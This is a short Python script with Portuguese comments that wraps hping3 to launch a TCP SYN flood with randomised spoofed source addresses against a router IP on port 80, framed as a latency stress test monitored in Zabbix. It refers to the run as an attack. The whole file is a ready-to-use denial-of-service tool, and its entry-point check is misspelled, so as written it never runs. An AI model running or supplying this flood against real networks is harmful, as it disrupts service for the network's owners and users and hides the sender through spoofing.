import subprocess
import os
import sys
import time

# --- CONFIGURAÇÕES ---

ALVO = "192.168.X.X"  # IP 
PORTA = "80"          # Porta comum (HTTP) para forçar o processamento
THREADS = 1           # O modo --flood já usa 100% da banda disponível por processo

def iniciar_stress_total():
    # Verifica se o script está rodando como ROOT (obrigatório para hping3)
    if os.geteuid() != 0:
        print("\n❌ ERRO: Este script PRECISA de privilégios de ROOT.")
        print("Execute com: sudo python3 nome_do_arquivo.py\n")
        sys.exit(1)

    print("-" * 50)
    print(f"🔥 INICIANDO STRESS TEST NO ROTEADOR: {ALVO}")
    print(f"🚀 MODO: TCP SYN FLOOD (Foco em elevar Latência/MS)")
    print("-" * 50)
    print("O gráfico do Zabbix deve começar a subir em instantes.")
    print("Pressione CTRL+C para parar o ataque imediatamente.")
    print("-" * 50)

    try:
        subprocess.run([
            "hping3", "-S", "--flood", "-V", "-p", PORTA, "--rand-source", ALVO
        ])

    except FileNotFoundError:
        print("❌ ERRO: 'hping3' não está instalado. Instale com: sudo apt install hping3")
    except KeyboardInterrupt:
        print("\n\n🛑 INTERROMPIDO PELO USUÁRIO.")
        print("Limpando processos e restaurando a rede...")
        os.system("pkill hping3")
        print("✅ Concluído.")

if _name_ == "_main_":
    iniciar_stress_total()